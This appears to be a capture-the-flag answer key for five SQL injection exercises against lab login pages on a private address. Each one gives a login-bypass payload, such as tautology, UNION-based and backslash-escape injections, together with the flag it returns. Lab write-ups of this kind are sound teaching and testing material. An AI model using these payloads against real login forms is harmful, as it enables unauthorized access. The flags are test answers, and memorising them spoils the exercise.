## 10.1
```bash
#Open http://192.168.100.10/sql1/
#Enter the following payload in the Password field and submit:
# ' or 1=1-- x
#Submit the returned flag on the platform
```

> **Answer:** `PJATK{oryes_a0e49ae}`

## 10.2
```bash
#Open http://192.168.100.10/sql2/
#Enter the following payload in the Password field and submit:
# ') or username='admin'-- x
#Submit the returned flag on the platform
```

> **Answer:** `PJATK{simpleSQLi_182bb10}`

## 10.3
```bash
#Open http://192.168.100.10/sql3/
#Enter the following payload in the Password field and submit:
# ') union select 'admin'-- x
#Submit the returned flag on the platform
```

> **Answer:** `PJATK{unionDATA_70fc57e}`

## 10.4
```bash
#Open http://192.168.100.10/sql4/
#Enter the following values and submit:
#Username:
# x" union select 'admin',md5('pjatk')-- x
#Password:
# pjatk
#Submit the returned flag on the platform
```

> **Answer:** `PJATK{everythingmustmatch_c2f1b09}`

## 10.5
```bash
#Open http://192.168.100.10/sql5/
#Enter the following values and submit:
#Username:
# xxxxxxxxx\
#Password:
# or 1=1-- x
#Submit the returned flag on the platform
```

> **Answer:** `PJATK{soOrderWrongIs_9f40127}`
